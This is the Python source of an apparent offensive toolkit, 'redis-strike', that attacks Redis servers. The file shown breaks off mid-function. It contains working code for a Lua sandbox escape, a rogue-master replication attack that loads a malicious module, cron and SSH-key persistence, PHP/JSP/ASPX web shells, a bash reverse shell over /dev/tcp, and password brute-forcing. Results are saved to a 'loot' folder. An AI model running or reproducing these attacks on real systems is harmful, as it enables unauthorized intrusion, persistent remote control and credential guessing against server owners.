#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
redis-strike — интерактивный набор для тестирования Redis-серверов.

Векторы:
  * CVE-2022-0543 — Lua sandbox escape в Debian/Ubuntu сборках Redis
  * CVE-2025-49844 (RediShell) — Lua use-after-free, RCE на 8.2.1 x86-64
  * CVE-2025-32023 — HyperLogLog OOB write (PoC, краш/повреждение памяти)
  * CVE-2015-4335 — детект загрузки Lua-байткода (Redis 2.8/3.x)
  * master/slave replication RCE (Redis 4.0–5.0.14) — доставка .so
    через поддельный master и MODULE LOAD
  * запись файлов без аутентификации — cron / authorized_keys / web shell
  * подбор пароля (requirepass / ACL)

Запуск:
    python3 redis_strike.py

Зависимости: только стандартная библиотека Python 3.8+.
Для replication-вектора нужен gcc на машине атакующего (собирает exp.so).
"""

from __future__ import annotations

import argparse
import getpass
import ipaddress
import json
import os
import posixpath
import random
import re
import shutil
import socket
import string
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from dataclasses import dataclass, field

ROOT = os.path.dirname(os.path.abspath(__file__))
MODULE_DIR = os.path.join(ROOT, "module")
MODULE_SRC = os.path.join(MODULE_DIR, "exp.c")
MODULE_SO = os.path.join(MODULE_DIR, "exp.so")
LOOT_DIR = os.path.join(ROOT, "loot")
EXPLOITS_DIR = os.path.join(ROOT, "exploits")
CVE49844_DIR = os.path.join(EXPLOITS_DIR, "cve_2025_49844")
CVE49844_WHEELS = os.path.join(EXPLOITS_DIR, "wheels")
CVE49844_VENV = os.path.join(EXPLOITS_DIR, ".venv")
CVE66373_DIR = os.path.join(EXPLOITS_DIR, "cve_2026_66373")
CVE66373_SCRIPT = os.path.join(CVE66373_DIR, "redis_6211_rce.py")
CVE66373_CALIBRATE = os.path.join(CVE66373_DIR, "calibrate.sh")
CVE66373_FETCH = os.path.join(CVE66373_DIR, "fetch_build.py")
CVE66373_PROFILES = os.path.join(CVE66373_DIR, "profiles")

VERSION = "1.3"

# ----------------------------------------------------------------------------
# консоль
# ----------------------------------------------------------------------------

_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


def _c(code: str, text: str) -> str:
    if not _COLOR:
        return text
    return f"\033[{code}m{text}\033[0m"


def banner() -> None:
    print(_c("1;36", r"""
  ____  ____  ____ ___ ____ _____   ____ _____ ___ _  _____
 |  _ \|  _ \|  __|_ _/ ___|_   _| / ___|_   _|_ _| |/ / __|
 | |_) | |_) | |_  | |\___ \ | |   \___ \ | |  | || ' /| _|
 |  _ <|  _ <|  _| | | ___) || |    ___) || |  | || . \| |__
 |_| \_\_| \_\___|___|____/ |_|   |____/ |_| |___|_|\_\____|
"""))
    print(_c("90", f"  redis-strike {VERSION} | CVE-2022-0543 | CVE-2025-49844 | "
                    f"CVE-2025-32023 | CVE-2026-66373 | replication RCE\n"))


def hr(title: str = "") -> None:
    line = "─" * 66
    if title:
        print(_c("36", f"── {title} ") + _c("36", "─" * max(0, 64 - len(title))))
    else:
        print(_c("90", line))


def ok(msg: str) -> None:
    print(_c("32", "[+] ") + msg)


def bad(msg: str) -> None:
    print(_c("31", "[-] ") + msg)


def info(msg: str) -> None:
    print(_c("90", "[*] ") + msg)


def warn(msg: str) -> None:
    print(_c("33", "[!] ") + msg)


def ask(prompt: str, default: str = "") -> str:
    suffix = f" [{default}]" if default else ""
    try:
        value = input(_c("36", prompt + suffix + ": ")).strip()
    except EOFError:
        return default
    return value or default


def ask_secret(prompt: str) -> str:
    if sys.stdin.isatty():
        try:
            return getpass.getpass(_c("36", prompt + ": "))
        except (EOFError, KeyboardInterrupt):
            return ""
    return ask(prompt)


def rand_name(prefix: str = "rstrike", n: int = 6) -> str:
    return prefix + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def save_loot(name: str, text: str) -> str | None:
    try:
        os.makedirs(LOOT_DIR, exist_ok=True)
        path = os.path.join(LOOT_DIR, name)
        with open(path, "w", encoding="utf-8", errors="replace") as fh:
            fh.write(text)
        return path
    except OSError:
        return None


# ----------------------------------------------------------------------------
# RESP-клиент
# ----------------------------------------------------------------------------


class RespError(Exception):
    def __init__(self, message: str):
        super().__init__(message)
        self.message = message


class NeedAuth(Exception):
    pass


class Redis:
    def __init__(self, host: str, port: int, password: str = "", username: str = "default",
                 timeout: float = 6.0):
        self.host = host
        self.port = port
        self.password = password or ""
        self.username = username or "default"
        self.timeout = timeout
        self.sock: socket.socket | None = None
        self.rf = None

    # -- соединение ---------------------------------------------------------
    def connect(self) -> None:
        self.close()
        self.sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        self.sock.settimeout(self.timeout)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.rf = self.sock.makefile("rb")

    def close(self) -> None:
        try:
            if self.rf:
                self.rf.close()
        except OSError:
            pass
        try:
            if self.sock:
                self.sock.close()
        except OSError:
            pass
        self.rf = None
        self.sock = None

    # -- auth ---------------------------------------------------------------
    def auth(self) -> None:
        if not self.password:
            return
        if self.username and self.username != "default":
            try:
                self.cmd("AUTH", self.username, self.password)
                return
            except RespError as exc:
                if "wrong number" not in str(exc).lower():
                    raise
        self.cmd("AUTH", self.password)

    # -- protocol -----------------------------------------------------------
    def _send(self, args) -> None:
        assert self.sock is not None
        out = bytearray(b"*%d\r\n" % len(args))
        for arg in args:
            if isinstance(arg, str):
                arg = arg.encode()
            elif isinstance(arg, int):
                arg = str(arg).encode()
            out += b"$%d\r\n" % len(arg)
            out += arg
            out += b"\r\n"
        self.sock.sendall(bytes(out))

    def _read_line(self) -> bytes:
        assert self.rf is not None
        line = self.rf.readline()
        if not line:
            raise ConnectionError("соединение закрыто")
        if not line.endswith(b"\r\n"):
            raise ConnectionError("битый ответ RESP")
        return line[:-2]

    def _read_reply(self):
        line = self._read_line()
        kind, rest = line[:1], line[1:]
        if kind in (b"+", b","):
            return rest.decode("utf-8", "replace")
        if kind == b"-":
            raise RespError(rest.decode("utf-8", "replace"))
        if kind == b":":
            return int(rest)
        if kind == b"(":
            return int(rest)
        if kind == b"#":
            return rest == b"t"
        if kind == b"_":
            return None
        if kind == b"$":
            size = int(rest)
            if size == -1:
                return None
            data = self.rf.read(size)
            self.rf.read(2)
            return data
        if kind == b"*" or kind == b"~":
            count = int(rest)
            if count == -1:
                return None
            return [self._read_reply() for _ in range(count)]
        if kind == b"%":
            count = int(rest)
            result = {}
            for _ in range(count):
                key = self._read_reply()
                result[key] = self._read_reply()
            return result
        raise ConnectionError(f"неизвестный тип ответа: {line[:40]!r}")

    def cmd(self, *args, timeout: float | None = None):
        if self.sock is None:
            raise ConnectionError("нет соединения")
        if timeout is not None:
            self.sock.settimeout(timeout)
        try:
            self._send(args)
            return self._read_reply()
        finally:
            if timeout is not None and self.sock is not None:
                self.sock.settimeout(self.timeout)


def open_target(host: str, port: int, password: str = "", username: str = "default",
                timeout: float = 6.0) -> Redis:
    r = Redis(host, port, password, username, timeout)
    r.connect()
    try:
        if password:
            r.auth()
        else:
            r.cmd("PING")
    except RespError as exc:
        r.close()
        text = str(exc)
        if "NOAUTH" in text.upper() or "AUTH" in text.upper():
            raise NeedAuth(text)
        raise
    except Exception:
        r.close()
        raise
    return r


# ----------------------------------------------------------------------------
# хелперы
# ----------------------------------------------------------------------------


def to_text(value) -> str:
    if value is None:
        return ""
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    if isinstance(value, list):
        return " ".join(to_text(v) for v in value)
    return str(value)


def cfg_get(r: Redis, name: str) -> str | None:
    try:
        reply = r.cmd("CONFIG", "GET", name)
    except RespError:
        return None
    if isinstance(reply, list) and len(reply) >= 2:
        return to_text(reply[1])
    return None


def cfg_set(r: Redis, name: str, value: str) -> None:
    r.cmd("CONFIG", "SET", name, value)


def can_set_dir(r: Redis) -> tuple[bool, str]:
    current = cfg_get(r, "dir")
    if current is None:
        return False, "CONFIG GET dir недоступен"
    try:
        r.cmd("CONFIG", "SET", "dir", current)
        return True, ""
    except RespError as exc:
        return False, str(exc)


def parse_info(raw) -> dict:
    text = to_text(raw)
    result = {}
    for line in text.splitlines():
        if not line or line.startswith("#") or ":" not in line:
            continue
        key, val = line.split(":", 1)
        result[key] = val
    return result


def server_info(r: Redis) -> dict:
    try:
        return parse_info(r.cmd("INFO"))
    except RespError:
        return {}


def dbsize(r: Redis) -> int | None:
    try:
        return int(r.cmd("DBSIZE"))
    except (RespError, ValueError, TypeError):
        return None


def shell_quote(text: str) -> str:
    return "'" + text.replace("'", "'\\''") + "'"


def lua_quote(text: str) -> str:
    return text.replace("\\", "\\\\").replace('"', '\\"').replace("\r", "\\r").replace("\n", "\\n")


def reverse_shell_cmd(host: str, port: int) -> str:
    return f"bash -i >& /dev/tcp/{host}/{port} 0>&1"


def guess_lhost(target_host: str) -> str:
    if target_host in ("127.0.0.1", "localhost", "::1"):
        return "127.0.0.1"
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        probe.connect((target_host, 9))
        ip = probe.getsockname()[0]
        probe.close()
        return ip
    except OSError:
        return "127.0.0.1"


# Fake-IP от Clash/sing-box, CGNAT и link-local — цель по таким адресам
# до нас не дозвонится, даже если cron/шелл сработали.
BOGUS_LHOST = tuple(ipaddress.ip_network(net) for net in
                    ("198.18.0.0/15", "100.64.0.0/10", "169.254.0.0/16"))


def lhost_is_reachable(ip: str, local_target: bool) -> bool:
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return False
    if addr.is_loopback:
        return local_target
    if addr.is_unspecified or addr.is_multicast or addr.is_link_local:
        return False
    if any(addr in net for net in BOGUS_LHOST):
        return False
    return True


def resolve_lhost(t: "Target", purpose: str = "reverse shell") -> str:
    """Возвращает адрес, по которому цель реально дозвонится, или ""."""
    local_target = t.host in ("127.0.0.1", "localhost", "::1")
    if t.lhost and lhost_is_reachable(t.lhost, local_target):
        return t.lhost
    if t.lhost:
        warn(f"LHOST {t.lhost} — fake-IP/VPN/CGNAT, цель до него не дозвонится")
        t.lhost = ""
    cand = guess_lhost(t.host)
    if cand and lhost_is_reachable(cand, local_target):
        return cand
    if cand:
        warn(f"маршрут до цели идёт через {cand} — это fake-IP прокси/VPN, "
             f"{purpose} не придёт")
        info("укажи внешний адрес вручную (публичный IP или туннель) "
             "или используй режим без слушателя")
    t.lhost = ask("LHOST (внешний адрес этой машины, Enter — без слушателя)", "")
    if t.lhost and not lhost_is_reachable(t.lhost, local_target):
        warn(f"{t.lhost} выглядит недостижимым для цели — проверь")
    return t.lhost


# ----------------------------------------------------------------------------
# запись файлов через CONFIG SET + SAVE
# ----------------------------------------------------------------------------


def write_file(r: Redis, dirpath: str, filename: str, payload: bytes) -> tuple[bool, str]:
    """Кладёт payload в <dirpath>/<filename> через RDB-дамп."""
    key = rand_name("rstrike:")
    old_dir = cfg_get(r, "dir")
    old_name = cfg_get(r, "dbfilename")
    try:
        cfg_set(r, "dir", dirpath)
        cfg_set(r, "dbfilename", filename)
        r.cmd("SET", key, payload)
        try:
            r.cmd("SAVE", timeout=90)
        except RespError as exc:
            if "background save" in str(exc).lower():
                time.sleep(2)
                r.cmd("SAVE", timeout=90)
            else:
                raise
        return True, ""
    except RespError as exc:
        return False, str(exc)
    except (OSError, ConnectionError) as exc:
        return False, f"соединение: {exc}"
    finally:
        try:
            r.cmd("DEL", key)
        except Exception:
            pass
        if old_dir is not None:
            try:
                cfg_set(r, "dir", old_dir)
            except Exception:
                pass
        if old_name is not None:
            try:
                cfg_set(r, "dbfilename", old_name)
            except Exception:
                pass


def write_cron(r: Redis, command: str) -> list[tuple[str, bool, str]]:
    results = []
    targets = [
        ("/etc/cron.d", "cron.d", True),
        ("/var/spool/cron/crontabs", "root", False),
        ("/var/spool/cron", "root", False),
    ]
    # Если dir/dbfilename уже смотрят в cron-каталог (частый след прошлых
    # попыток), начинаем с них: именно эта связка заведомо существует.
    cfg_dir = (cfg_get(r, "dir") or "").rstrip("/") or "/"
    cfg_name = cfg_get(r, "dbfilename") or ""
    if cfg_dir == "/etc/cron.d":
        targets.insert(0, ("/etc/cron.d", "cron.d", True))
    elif cfg_dir in ("/var/spool/cron/crontabs", "/var/spool/cron"):
        targets.insert(0, (cfg_dir, "root", False))
    elif cfg_dir == "/etc" and cfg_name in ("crontab", "root"):
        targets.insert(0, ("/etc", cfg_name, True))

    for dirpath, kind, needs_user in targets:
        fname = rand_name("rstrike") if kind == "cron.d" else kind
        user_field = "root " if needs_user else ""
        line = f"*/1 * * * * {user_field}/bin/bash -c {shell_quote(command)}\n"
        reboot = f"@reboot {user_field}/bin/bash -c {shell_quote(command)}\n"
        payload = ("\n\n" + line + reboot).encode()
        success, err = write_file(r, dirpath, fname, payload)
        results.append((f"{dirpath}/{fname}", success, err))
    return results


def cron_beacon_command(key: str) -> str:
    """Команда, которая стучится в Redis цели. Работает без слушателя и NAT."""
    fmt = (f"*3\\r\\n\\$3\\r\\nSET\\r\\n\\${len(key)}\\r\\n{key}\\r\\n"
           f"\\$4\\r\\nyeah\\r\\n")
    return ("command -v redis-cli >/dev/null 2>&1 && "
            f"redis-cli -h 127.0.0.1 -p 6379 set {key} yeah >/dev/null 2>&1 || "
            "{ exec 3<>/dev/tcp/127.0.0.1/6379; "
            f'printf "{fmt}" >&3; }}')


def wait_for_beacon(r: Redis, key: str, seconds: int = 75,
                    tick: int = 3, progress=info) -> bool:
    deadline = time.time() + seconds
    announced = False
    while time.time() < deadline:
        try:
            if to_text(r.cmd("GET", key)) == "yeah":
                return True
        except RespError:
            pass
        except (OSError, ConnectionError):
            return False
        if not announced:
            progress(f"жду cron до {seconds} с (ключ {key})")
            announced = True
        time.sleep(tick)
    return False


def write_ssh_key(r: Redis, pubkey: str) -> list[tuple[str, bool, str]]:
    content = ("\n\n" + pubkey.strip() + "\n").encode()
    results = []
    for dirpath in ("/root/.ssh", "/home/redis/.ssh", "/var/lib/redis/.ssh", "/home/ubuntu/.ssh"):
        success, err = write_file(r, dirpath, "authorized_keys", content)
        results.append((f"{dirpath}/authorized_keys", success, err))
    return results


WEBROOTS = [
    "/var/www/html",
    "/var/www",
    "/usr/share/nginx/html",
    "/var/lib/nginx/html",
    "/usr/local/nginx/html",
    "/srv/http",
    "/opt/htdocs",
    "/app",
    "/code",
    "/www",
]

SHELLS = {
    "php": ("<?php\n"
            "if (isset($_REQUEST['cmd'])) {\n"
            "    echo \"<pre>\";\n"
            "    echo shell_exec($_REQUEST['cmd']);\n"
            "    echo \"</pre>\";\n"
            "}\n"
            "?>\n"),
    "jsp": ("<%@ page import=\"java.util.*,java.io.*\" %><%\n"
            "String c = request.getParameter(\"cmd\");\n"
            "if (c != null) {\n"
            "    String[] k = new String[]{\"/bin/sh\", \"-c\", c};\n"
            "    Process p = Runtime.getRuntime().exec(k);\n"
            "    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));\n"
            "    String l;\n"
            "    while ((l = br.readLine()) != null) { out.println(l); }\n"
            "}\n"
            "%>\n"),
    "aspx": ("<%@ Page Language=\"C#\" %><script runat=\"server\">\n"
             "void Page_Load(object sender, EventArgs e) {\n"
             "    string c = Request[\"cmd\"];\n"
             "    if (c != null) {\n"
             "        System.Diagnostics.Process p = new System.Diagnostics.Process();\n"
             "        p.StartInfo.FileName = \"/bin/sh\";\n"
             "        p.StartInfo.Arguments = \"-c \" + c;\n"
             "        p.StartInfo.UseShellExecute = false;\n"
             "        p.StartInfo.RedirectStandardOutput = true;\n"
             "        p.Start();\n"
             "        Response.Write(\"<pre>\" + p.StandardOutput.ReadToEnd() + \"</pre>\");\n"
             "    }\n"
             "}\n"
             "</script>\n"),
}

SHELL_EXT = {"php": "php", "jsp": "jsp", "aspx": "aspx"}


def write_webshell(r: Redis, kind: str, base_url: str = "", custom_root: str = "") -> list[tuple[str, bool, str]]:
    results = []
    roots = [custom_root] if custom_root else WEBROOTS
    ext = SHELL_EXT[kind]
    fname = rand_name("rstrike") + "." + ext
    payload = ("\n\n" + SHELLS[kind]).encode()
    for root in roots:
        success, err = write_file(r, root, fname, payload)
        results.append((f"{root}/{fname}", success, err))
        if success and base_url:
            url = base_url.rstrip("/") + "/" + fname + "?cmd=id"
            try:
                with urllib.request.urlopen(url, timeout=8) as resp:
                    body = resp.read(4096).decode("utf-8", "replace")
                if re.search(r"uid=\d+", body):
                    results.append((url, True, "шелл отвечает"))
                else:
                    results.append((url, False, "нет uid в ответе"))
            except (urllib.error.URLError, OSError, ValueError) as exc:
                results.append((url, False, f"http: {exc}"))
        if success:
            break
    return results


# ----------------------------------------------------------------------------
# CVE-2022-0543 — Lua sandbox escape
# ----------------------------------------------------------------------------


LUA_LIBS = [
    "/usr/lib/x86_64-linux-gnu/liblua5.1.so.0",
    "/usr/lib/aarch64-linux-gnu/liblua5.1.so.0",
    "/usr/lib/arm-linux-gnueabihf/liblua5.1.so.0",
    "/usr/lib/i386-linux-gnu/liblua5.1.so.0",
    "/usr/lib64/liblua5.1.so.0",
    "/usr/lib/liblua5.1.so.0",
    "/usr/local/lib/liblua5.1.so.0",
    "/lib/x86_64-linux-gnu/liblua5.1.so.0",
]

LUA_TEMPLATE = """local lib = package.loadlib("%LIB%", "luaopen_io")
if lib == nil then return "ERR_NO_LOADLIB" end
local ok, io = pcall(lib)
if not ok or io == nil then return "ERR_NO_IO" end
local p = io.popen("%CMD%", "r")
if p == nil then return "ERR_NO_POPEN" end
local out = p:read("*a")
p:close()
return out
"""


def lua_script(lib: str, command: str) -> str:
    return LUA_TEMPLATE.replace("%LIB%", lua_quote(lib)).replace("%CMD%", lua_quote(command))


def lua_rce(r: Redis, command: str, libs: list[str] | None = None) -> tuple[bool, str, str]:
    """Пробует CVE-2022-0543. Возвращает (успех, вывод, последняя ошибка)."""
    last = "нет доступных библиотек"
    for lib in (libs or LUA_LIBS):
        try:
            reply = r.cmd("EVAL", lua_script(lib, command), 0, timeout=30)
        except RespError as exc:
            text = str(exc)
            if "nonexistent global variable 'package'" in text:
                return (False, "", "strict lua включён: package/loadlib недоступны, "
                                   "CVE-2022-0543 на этой сборке мимо")
            last = text
            continue
        except (OSError, ConnectionError) as exc:
            return False, "", f"соединение потеряно: {exc}"
        text = to_text(reply)
        if text == "ERR_NO_LOADLIB":
            last = f"{lib}: loadlib вернул nil"
            continue
        if text in ("ERR_NO_IO", "ERR_NO_POPEN"):
            last = f"{lib}: {text}"
            continue
        return True, text, ""
    return False, "", last


# ----------------------------------------------------------------------------
# replication RCE
# ----------------------------------------------------------------------------


class RogueMaster(threading.Thread):
    """Мини-сервер, который отвечает на PSYNC и отдаёт произвольные байты
    как RDB-дамп. Redis-цель сохраняет их в dbfilename."""

    def __init__(self, payload: bytes, lport: int):
        super().__init__(daemon=True)
        self.payload = payload
        self.lport = lport
        self.sent = threading.Event()
        self.delivered = False
        self.error: str | None = None
        self.sock: socket.socket | None = None
        self._stop = threading.Event()

    def bind(self) -> bool:
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.sock.bind(("0.0.0.0", self.lport))
            self.sock.listen(1)
            self.sock.settimeout(1.0)
            return True
        except OSError as exc:
            self.error = f"порт {self.lport}: {exc}"
            return False

    def stop(self) -> None:
        self._stop.set()

    def run(self) -> None:
        assert self.sock is not None
        conn = None
        try:
            while not self._stop.is_set():
                try:
                    conn, _ = self.sock.accept()
                    break
                except socket.timeout:
                    continue
            if conn is None:
                self.error = self.error or "цель не подключилась"
                return
            conn.settimeout(20)
            rf = conn.makefile("rb")
            while True:
                line = rf.readline()
                if not line:
                    self.error = "цель закрыла соединение до PSYNC"
                    return
                if line.startswith(b"*"):
                    try:
                        argc = int(line[1:].strip())
                    except ValueError:
                        return
                    args = []
                    for _ in range(argc):
                        header = rf.readline()
                        if not header.startswith(b"$"):
                            return
                        size = int(header[1:].strip())
                        args.append(rf.read(size))
                        rf.read(2)
                    cmd = args[0].upper() if args else b""
                else:
                    parts = line.split()
                    cmd = parts[0].upper() if parts else b""
                    args = parts

                if cmd == b"PING":
                    conn.sendall(b"+PONG\r\n")
                elif cmd == b"REPLCONF":
                    conn.sendall(b"+OK\r\n")
                elif cmd in (b"PSYNC", b"SYNC"):
                    conn.sendall(b"+FULLRESYNC " + b"Z" * 40 + b" 0\r\n")
                    conn.sendall(b"$" + str(len(self.payload)).encode() + b"\r\n")
                    conn.sendall(self.payload)
                    self.delivered = True
                    self.sent.set()
                    time.sleep(0.8)
                    return
                else:
                    conn.sendall(b"+OK\r\n")
        except (OSError, ValueError) as exc:
            self.error = str(exc)
        finally:
            if not self.delivered:
                self.sent.set()
            try:
                if conn:
                    conn.close()
            except OSError:
                pass
            try:
                self.sock.close()
            except OSError:
                pass


def ensure_module(module_path: str | None = None) -> tuple[str | None, str]:
    """Собирает exp.so из exp.c, если ещё не собран."""
    if module_path:
        if not os.path.isfile(module_path):
            return None, f"файл не найден: {module_path}"
        return module_path, ""
    if not os.path.isfile(MODULE_SRC):
        return None, f"нет исходника модуля: {MODULE_SRC}"
    if os.path.isfile(MODULE_SO) and os.path.getmtime(MODULE_SO) >= os.path.getmtime(MODULE_SRC):
        return MODULE_SO, ""
    gcc = shutil.which("gcc") or shutil.which("cc")
    if not gcc:
        return None, "gcc не найден — укажи готовый .so вручную"
    info(f"сборка модуля: {gcc} -O2 -fPIC -shared exp.c")
    try:
        proc = subprocess.run(
            [gcc, "-fPIC", "-shared", "-O2", "-Wall", "-Wextra", "-o", MODULE_SO, MODULE_SRC],
            cwd=MODULE_DIR, capture_output=True, text=True, timeout=120,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return None, f"сборка не удалась: {exc}"
    if proc.returncode != 0:
        return None, f"gcc: {proc.stderr.strip()[:400]}"
    if not os.path.isfile(MODULE_SO):
        return None, "gcc отработал, но exp.so не появился"
    ok(f"модуль собран: {MODULE_SO} ({os.path.getsize(MODULE_SO)} байт)")
    return MODULE_SO, ""


def version_tuple(text: str) -> tuple[int, int, int] | None:
    match = re.match(r"(\d+)\.(\d+)\.(\d+)", text or "")
    if not match:
        return None
    return tuple(int(part) for part in match.groups())


def replication_supported(r: Redis) -> tuple[bool, str]:
    ver = version_tuple(server_info(r).get("redis_version", ""))
    if ver and ver < (4, 0, 0):
        return False, (
            f"Redis {'.'.join(map(str, ver))}: модулей ещё нет (MODULE появился в 4.0). "
            "Для 2.8/3.x — cron/SSH или CVE-2015-4335 (Lua bytecode escape).")
    if ver and ver >= (6, 0, 0):
        return False, (
            f"Redis {'.'.join(map(str, ver))}: загрузчик модуля проверяет x-бит "
            "(access X_OK), а файл из RDB получает режим 0644. Вектор рабочий на "
            "Redis 4.0–5.0.14. Для этой цели — cron/SSH/CVE-2022-0543/CVE-2025-49844.")
    return True, ""


def replication_rce(r: Redis, lhost: str, lport: int, module_path: str | None = None,
                    progress=info) -> tuple[bool, str]:
    """Доставляет модуль через SLAVEOF и загружает его командой MODULE LOAD."""
    supported, reason = replication_supported(r)
    if not supported:
        return False, reason

    module_file, err = ensure_module(module_path)
    if not module_file:
        return False, err

    mod_cmd = cfg_get(r, "enable-module-command")
    if mod_cmd is not None and mod_cmd.lower() in ("no", "local"):
        return False, f"MODULE LOAD запрещён на цели (enable-module-command={mod_cmd})"

    can_dir, dir_err = can_set_dir(r)
    if not can_dir:
        return False, "CONFIG SET dir заблокирован (Redis 7: enable-protected-configs no)"

    target_dir = cfg_get(r, "dir") or "."
    old_name = cfg_get(r, "dbfilename") or "dump.rdb"
    try:
        payload = open(module_file, "rb").read()
    except OSError as exc:
        return False, f"не могу прочитать модуль: {exc}"

    progress(f"модуль {len(payload)} байт, rogue master на {lhost}:{lport}")

    rogue: RogueMaster | None = None
    for attempt in range(3):
        rogue = RogueMaster(payload, lport)
        if rogue.bind():
            break
        rogue = None
        lport += 1
    if rogue is None:
        return False, f"не смог занять порт {lport}"

    rogue.start()
    time.sleep(0.3)
    try:
        progress(f"CONFIG SET dbfilename exp.so")
        cfg_set(r, "dbfilename", "exp.so")
        progress(f"SLAVEOF {lhost} {lport}")
        r.cmd("SLAVEOF", lhost, lport)
        if not rogue.sent.wait(20):
            return False, rogue.error or "таймаут ожидания синхронизации"
        if not rogue.delivered:
            return False, rogue.error or "payload не доставлен"
        # даём цели принять RDB и переименовать временный файл в exp.so
        time.sleep(2.5)
    except RespError as exc:
        return False, f"репликация: {exc}"
    finally:
        try:
            r.cmd("SLAVEOF", "NO", "ONE")
        except Exception:
            pass

    time.sleep(1.0)
    target_path = posixpath.join(target_dir, "exp.so")
    progress(f"MODULE LOAD {target_path}")
    last = ""
    for attempt in range(6):
        try:
            r.cmd("MODULE", "LOAD", target_path, timeout=20)
            try:
                r.cmd("CONFIG", "SET", "dbfilename", old_name)
            except Exception:
                pass
            return True, target_path
        except RespError as exc:
            last = str(exc)
            if "already loaded" in last.lower():
                return True, target_path
            time.sleep(1)
    try:
        r.cmd("CONFIG", "SET", "dbfilename", old_name)
    except Exception:
        pass
    if "execute permissions" in last.lower():
        return False, ("Redis >= 6 проверяет x-бит у модуля. Файл записан как "
                       f"{target_path}, но загрузить его нельзя без chmod +x на цели. "
                       "Используй Redis 4.0–5.0.14 или CVE-2022-0543/CVE-2025-49844.")
    return False, last


def module_exec(r: Redis, command: str) -> tuple[bool, str]:
    try:
        reply = r.cmd("system.exec", command, timeout=60)
    except RespError as exc:
        return False, str(exc)
    return True, to_text(reply)


def module_cleanup(r: Redis) -> None:
    try:
        r.cmd("MODULE", "UNLOAD", "system")
    except Exception:
        pass
    try:
        r.cmd("SLAVEOF", "NO", "ONE")
    except Exception:
        pass


# ----------------------------------------------------------------------------
# брутфорс
# ----------------------------------------------------------------------------


COMMON_PASSWORDS = [
    "redis", "root", "password", "123456", "12345678", "123456789", "admin",
    "admin123", "P@ssw0rd", "Passw0rd", "p@ssword", "qwerty", "qwerty123",
    "letmein", "welcome", "changeme", "secret", "default", "test", "guest",
    "foobared", "redis123", "redis@123", "ReDis@123", "redispass", "Redis123",
    "toor", "pass", "pass123", "1234", "12345", "1q2w3e4r", "abc123",
    "master", "slave", "db", "database", "dev", "prod", "stage", "ubuntu",
    "r3d1s", "Redis@2023", "Redis@2024", "redis!@#", "StrongPass123",
]


def brute_force(host: str, port: int, username: str, wordlist: str = "") -> str | None:
    passwords = list(COMMON_PASSWORDS)
    if wordlist:
        try:
            with open(wordlist, "r", encoding="utf-8", errors="replace") as fh:
                extra = [line.strip() for line in fh if line.strip()]
            passwords = extra + [p for p in passwords if p not in extra]
        except OSError as exc:
            bad(f"не могу открыть словарь: {exc}")
    seen = set()
    for idx, password in enumerate(passwords, 1):
        if password in seen:
            continue
        seen.add(password)
        client = Redis(host, port, password, username, timeout=3)
        try:
            client.connect()
            client.auth()
            client.cmd("PING")
            client.close()
            return password
        except (RespError, OSError):
            try:
                client.close()
            except Exception:
                pass
            if idx % 10 == 0:
                print(_c("90", f"\r[*] проверено {idx}/{len(passwords)}"), end="", flush=True)
    print()
    return None


# ----------------------------------------------------------------------------
# CVE-матрица и свежие эксплоиты (Redis 6/7/8)
# ----------------------------------------------------------------------------


def _ver_at_least(ver: tuple[int, int, int], fixed: tuple[int, int, int]) -> bool:
    return ver >= fixed


def _branch_fixed(ver: tuple[int, int, int], fixes: dict) -> bool:
    """True, если версия в ветке уже содержит фикс; False для устаревших веток."""
    key = (ver[0], ver[1])
    if key in fixes:
        return _ver_at_least(ver, fixes[key])
    return False


def _stream_uaf_vulnerable(ver: tuple[int, int, int]) -> bool:
    if ver < (5, 0, 0):
        return False  # streams появились в 5.0
    fixes = {(6, 2): (6, 2, 23), (7, 2): (7, 2, 15), (7, 4): (7, 4, 10),
             (8, 2): (8, 2, 8), (8, 4): (8, 4, 5), (8, 6): (8, 6, 5),
             (8, 8): (8, 8, 0)}
    branch = (ver[0], ver[1])
    if branch in fixes:
        return ver < fixes[branch]
    return True  # 5.0/6.0/7.0/8.0 — EOL без бэкпорта


def cve_rows(ver: tuple[int, int, int] | None) -> list[tuple[str, str, bool | None]]:
    """(cve, описание, уязвим?) — None значит «проверять эксплуатацией»."""
    rows: list[tuple[str, str, bool | None]] = []
    if ver is None:
        return [("CVE-2022-0543", "Debian/Ubuntu Lua sandbox", None),
                ("CVE-2025-49844", "Lua UAF RCE", None),
                ("CVE-2025-32023", "HLL OOB write", None),
                ("CVE-2026-66373", "stream NACK double free", None)]

    old_lua = ver < (2, 8, 21) or ((3, 0, 0) <= ver < (3, 0, 2))
    rows.append(("CVE-2015-4335", "Lua bytecode escape (2.8/3.x)", old_lua))
    rows.append(("CVE-2022-0543", "Debian/Ubuntu Lua sandbox", None))

    fixed_31449 = {(6, 2): (6, 2, 16), (7, 2): (7, 2, 6), (7, 4): (7, 4, 1),
                   (8, 0): (8, 0, 0), (8, 2): (8, 2, 0)}
    rows.append(("CVE-2024-31449", "Lua bit stack overflow",
                 ver >= (2, 8, 18) and not _branch_fixed(ver, fixed_31449)))

    fixed_32023 = {(6, 2): (6, 2, 19), (7, 2): (7, 2, 10), (7, 4): (7, 4, 5),
                   (8, 0): (8, 0, 3), (8, 2): (8, 2, 0)}
    rows.append(("CVE-2025-32023", "HyperLogLog OOB write",
                 not _branch_fixed(ver, fixed_32023)))

    fixed_49844 = {(6, 2): (6, 2, 20), (7, 2): (7, 2, 11), (7, 4): (7, 4, 6),
                   (8, 0): (8, 0, 4), (8, 2): (8, 2, 2)}
    rows.append(("CVE-2025-49844", "Lua UAF RCE (RediShell)",
                 not _branch_fixed(ver, fixed_49844)))

    rows.append(("CVE-2026-66373", "stream NACK double free",
                 _stream_uaf_vulnerable(ver)))
    return rows


def print_cve_matrix(ver: tuple[int, int, int] | None,
                     lua_package: bool | None = None) -> None:
